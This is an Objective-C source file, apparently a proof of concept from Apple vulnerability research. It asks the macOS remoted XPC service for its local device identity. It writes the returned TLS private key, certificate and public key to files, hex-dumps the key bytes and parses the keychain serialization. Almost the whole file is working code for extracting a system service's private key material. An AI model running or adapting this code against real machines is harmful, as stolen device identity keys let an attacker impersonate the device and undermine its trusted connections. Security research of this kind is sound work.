// remoted_extract_identity.m — Extract and save remoted TLS identity to files
// Saves identity_key.bin and identity_cert.der to artifacts/remoted-xpc/

#import <Foundation/Foundation.h>
#import <Security/Security.h>
#include <xpc/xpc.h>
#include <stdio.h>

static xpc_object_t send_cmd(const char *cmd) {
    xpc_connection_t conn = xpc_connection_create_mach_service("com.apple.remoted", NULL, 0);
    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);
    __block xpc_object_t reply = NULL;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg, "cmd", cmd);
    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_global_queue(0, 0),
        ^(xpc_object_t response) {
            if (response && xpc_get_type(response) != XPC_TYPE_ERROR) {
                reply = response;
                xpc_retain(response);
            }
            dispatch_semaphore_signal(sem);
        });
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
    xpc_connection_cancel(conn);
    xpc_release(msg);
    return reply;
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        NSString *artifactDir = @"/Users/dmaynor/code/apple-vuln-research/artifacts/remoted-xpc";

        printf("=== Extracting remoted TLS Identity ===\n");
        printf("UID: %d\n\n", getuid());

        xpc_object_t reply = send_cmd("get_local_device_identity");
        if (!reply) {
            printf("ERROR: No reply\n");
            return 1;
        }

        xpc_object_t identity = xpc_dictionary_get_dictionary(reply, "identity");
        if (!identity) {
            printf("ERROR: No identity dict in reply\n");
            xpc_release(reply);
            return 1;
        }

        // Extract key
        size_t key_len = 0;
        const void *key_data = xpc_dictionary_get_data(identity, "identity_key", &key_len);
        if (key_data && key_len > 0) {
            NSString *keyPath = [artifactDir stringByAppendingPathComponent:@"identity_key.bin"];
            NSData *keyNSData = [NSData dataWithBytes:key_data length:key_len];
            [keyNSData writeToFile:keyPath atomically:YES];
            printf("Key: %zu bytes → %s\n", key_len, [keyPath UTF8String]);

            // Hex dump first 64 bytes
            const uint8_t *kb = (const uint8_t *)key_data;
            printf("Key hex (first 64): ");
            for (int i = 0; i < 64 && i < (int)key_len; i++) printf("%02x", kb[i]);
            printf("\n");

            // Parse Apple keychain serialization format
            // Format: 04 82 LLLL (OCTET STRING length)
            //   31 82 LLLL (SET)
            //     30 81 LL (SEQUENCE)
            //       0c LL ... (UTF8STRING - key label like "rk")
            //       31 81 LL (SET)
            //         30 LL (SEQUENCE)
            //           0c LL ... (UTF8STRING - attribute name like "pub")
            //           04 LL ... (OCTET STRING - attribute value)
            printf("\nParsing Apple keychain serialization:\n");
            size_t pos = 0;
            if (key_len > 4 && kb[0] == 0x04) { // OCTET STRING wrapper
                int hdr = 2;
                if (kb[1] & 0x80) hdr = 2 + (kb[1] & 0x7F);
                printf("  Outer OCTET STRING: %d byte header\n", hdr);
                pos = hdr;
            }
            // Walk the SET
            if (pos < key_len && kb[pos] == 0x31) { // SET
                int hdr = 2;
                if (kb[pos+1] & 0x80) hdr = 2 + (kb[pos+1] & 0x7F);
                printf("  SET at offset %zu, %d byte header\n", pos, hdr);
                pos += hdr;
            }
            // Walk sequences looking for attribute pairs
            while (pos < key_len - 2) {
                if (kb[pos] == 0x30) { // SEQUENCE
                    size_t seq_start = pos;
                    int seq_hdr = 2;
                    size_t seq_len = kb[pos+1];
                    if (kb[pos+1] & 0x80) {
                        int lb = kb[pos+1] & 0x7F;
                        seq_hdr = 2 + lb;
                        seq_len = 0;
                        for (int i = 0; i < lb; i++) seq_len = (seq_len << 8) | kb[pos+2+i];
                    }
                    size_t seq_end = seq_start + seq_hdr + seq_len;
                    pos += seq_hdr;

                    // First element should be UTF8STRING (label)
                    if (pos < seq_end && kb[pos] == 0x0c) {
                        int str_len = kb[pos+1];
                        char label[64] = {0};
                        if (str_len < 63) memcpy(label, kb+pos+2, str_len);
                        printf("  Attribute: \"%s\" (at offset %zu)\n", label, seq_start);
                        pos += 2 + str_len;

                        // Next should be SET containing SEQUENCE of name+value pairs
                        if (pos < seq_end && kb[pos] == 0x31) {
                            int set_hdr = 2;
                            if (kb[pos+1] & 0x80) set_hdr = 2 + (kb[pos+1] & 0x7F);
                            pos += set_hdr;

                            while (pos < seq_end - 2) {
                                if (kb[pos] == 0x30) { // Inner SEQUENCE
                                    int ihdr = 2;
                                    size_t ilen = kb[pos+1];
                                    if (kb[pos+1] & 0x80) {
                                        int lb = kb[pos+1] & 0x7F;
                                        ihdr = 2 + lb;
                                        ilen = 0;
                                        for (int i = 0; i < lb; i++) ilen = (ilen << 8) | kb[pos+2+i];
                                    }
                                    size_t iend = pos + ihdr + ilen;
                                    pos += ihdr;

                                    // Name (UTF8STRING)
                                    char name[64] = {0};
                                    if (pos < iend && kb[pos] == 0x0c) {
                                        int nl = kb[pos+1];
                                        if (nl < 63) memcpy(name, kb+pos+2, nl);
                                        pos += 2 + nl;
                                    }
                                    // Value (OCTET STRING or other)
                                    if (pos < iend) {
                                        uint8_t vtag = kb[pos];
                                        int vhdr = 2;
                                        size_t vlen = kb[pos+1];
                                        if (kb[pos+1] & 0x80) {
                                            int lb = kb[pos+1] & 0x7F;
                                            vhdr = 2 + lb;
                                            vlen = 0;
                                            for (int i = 0; i < lb; i++) vlen = (vlen << 8) | kb[pos+2+i];
                                        }
                                        printf("    %s: tag=0x%02x, %zu bytes", name, vtag, vlen);
                                        if (vlen <= 16) {
                                            printf(" = ");
                                            for (size_t i = 0; i < vlen; i++) printf("%02x", kb[pos+vhdr+i]);
                                        } else if (vlen == 32) {
                                            printf(" (SHA-256?)");
                                        } else if (vlen == 65) {
                                            printf(" (EC P-256 uncompressed point?)");
                                        }
                                        printf("\n");
                                    }
                                    pos = iend;
                                } else {
                                    pos++;
                                }
                            }
                        }
                    }
                    pos = seq_end;
                } else {
                    pos++;
                }
            }
        }

        // Extract certificate
        size_t cert_len = 0;
        const void *cert_data = xpc_dictionary_get_data(identity, "identity_cert", &cert_len);
        if (cert_data && cert_len > 0) {
            NSString *certPath = [artifactDir stringByAppendingPathComponent:@"identity_cert.der"];
            NSData *certNSData = [NSData dataWithBytes:cert_data length:cert_len];
            [certNSData writeToFile:certPath atomically:YES];
            printf("\nCert: %zu bytes → %s\n", cert_len, [certPath UTF8String]);

            // Parse with Security framework
            CFDataRef certCF = CFDataCreate(NULL, cert_data, cert_len);
            SecCertificateRef cert = SecCertificateCreateWithData(NULL, certCF);
            if (cert) {
                CFStringRef subject = SecCertificateCopySubjectSummary(cert);
                if (subject) {
                    char buf[256];
                    CFStringGetCString(subject, buf, sizeof(buf), kCFStringEncodingUTF8);
                    printf("Subject: %s\n", buf);
                    CFRelease(subject);
                }

                CFDataRef serial = SecCertificateCopySerialNumberData(cert, NULL);
                if (serial) {
                    printf("Serial: ");
                    const uint8_t *s = CFDataGetBytePtr(serial);
                    for (CFIndex i = 0; i < CFDataGetLength(serial); i++) printf("%02x", s[i]);
                    printf("\n");
                    CFRelease(serial);
                }

                SecKeyRef pubKey = SecCertificateCopyKey(cert);
                if (pubKey) {
                    CFDictionaryRef attrs = SecKeyCopyAttributes(pubKey);
                    if (attrs) {
                        CFStringRef ktype = CFDictionaryGetValue(attrs, kSecAttrKeyType);
                        CFNumberRef ksize = CFDictionaryGetValue(attrs, kSecAttrKeySizeInBits);
                        if (ktype) {
                            char buf[128];
                            CFStringGetCString(ktype, buf, sizeof(buf), kCFStringEncodingUTF8);
                            printf("Public Key Type: %s\n", buf);
                        }
                        if (ksize) {
                            int bits = 0;
                            CFNumberGetValue(ksize, kCFNumberIntType, &bits);
                            printf("Public Key Size: %d bits\n", bits);
                        }
                        CFRelease(attrs);
                    }

                    // Export public key
                    CFDataRef pubKeyData = SecKeyCopyExternalRepresentation(pubKey, NULL);
                    if (pubKeyData) {
                        printf("Public Key Export: %ld bytes\n", CFDataGetLength(pubKeyData));
                        const uint8_t *pkb = CFDataGetBytePtr(pubKeyData);
                        printf("Public Key Hex: ");
                        for (CFIndex i = 0; i < CFDataGetLength(pubKeyData) && i < 32; i++)
                            printf("%02x", pkb[i]);
                        printf("...\n");

                        // Save public key
                        NSString *pubPath = [artifactDir stringByAppendingPathComponent:@"identity_pubkey.der"];
                        [(NSData *)pubKeyData writeToFile:pubPath atomically:YES];
                        printf("Public key → %s\n", [pubPath UTF8String]);
                        CFRelease(pubKeyData);
                    }
                    CFRelease(pubKey);
                }

                // Try to get full cert details
                CFDictionaryRef certProps = SecCertificateCopyValues(cert, NULL, NULL);
                if (certProps) {
                    printf("\nCertificate Properties (%ld):\n", (long)CFDictionaryGetCount(certProps));
                    // Enumerate keys
                    CFIndex count = CFDictionaryGetCount(certProps);
                    const void **keys = malloc(sizeof(void*) * count);
                    const void **vals = malloc(sizeof(void*) * count);
                    CFDictionaryGetKeysAndValues(certProps, keys, vals);
                    for (CFIndex i = 0; i < count; i++) {
                        char keyBuf[256];
                        CFStringGetCString((CFStringRef)keys[i], keyBuf, sizeof(keyBuf), kCFStringEncodingUTF8);
                        if (CFGetTypeID(vals[i]) == CFDictionaryGetTypeID()) {
                            CFDictionaryRef propDict = (CFDictionaryRef)vals[i];
                            CFStringRef localLabel = CFDictionaryGetValue(propDict, kSecPropertyKeyLocalizedLabel);
                            CFStringRef label = CFDictionaryGetValue(propDict, kSecPropertyKeyLabel);
                            CFTypeRef val = CFDictionaryGetValue(propDict, kSecPropertyKeyValue);
                            char lBuf[256] = {0};
                            if (localLabel) CFStringGetCString(localLabel, lBuf, sizeof(lBuf), kCFStringEncodingUTF8);
                            else if (label) CFStringGetCString((CFStringRef)label, lBuf, sizeof(lBuf), kCFStringEncodingUTF8);

                            if (val && CFGetTypeID(val) == CFStringGetTypeID()) {
                                char vBuf[512];
                                CFStringGetCString(val, vBuf, sizeof(vBuf), kCFStringEncodingUTF8);
                                printf("  %s: %s\n", lBuf, vBuf);
                            } else if (val && CFGetTypeID(val) == CFDateGetTypeID()) {
                                CFDateFormatterRef fmt = CFDateFormatterCreate(NULL, NULL, kCFDateFormatterFullStyle, kCFDateFormatterFullStyle);
                                CFStringRef dateStr = CFDateFormatterCreateStringWithDate(NULL, fmt, (CFDateRef)val);
                                if (dateStr) {
                                    char dBuf[256];
                                    CFStringGetCString(dateStr, dBuf, sizeof(dBuf), kCFStringEncodingUTF8);
                                    printf("  %s: %s\n", lBuf, dBuf);
                                    CFRelease(dateStr);
                                }
                                CFRelease(fmt);
                            } else {
                                printf("  %s: (type %lu)\n", lBuf, val ? CFGetTypeID(val) : 0);
                            }
                        }
                    }
                    free(keys);
                    free(vals);
                    CFRelease(certProps);
                }

                CFRelease(cert);
            } else {
                printf("ERROR: Certificate parse failed\n");
            }
            CFRelease(certCF);
        }

        xpc_release(reply);
        printf("\n=== Extraction complete ===\n");
    }
    return 0;
}
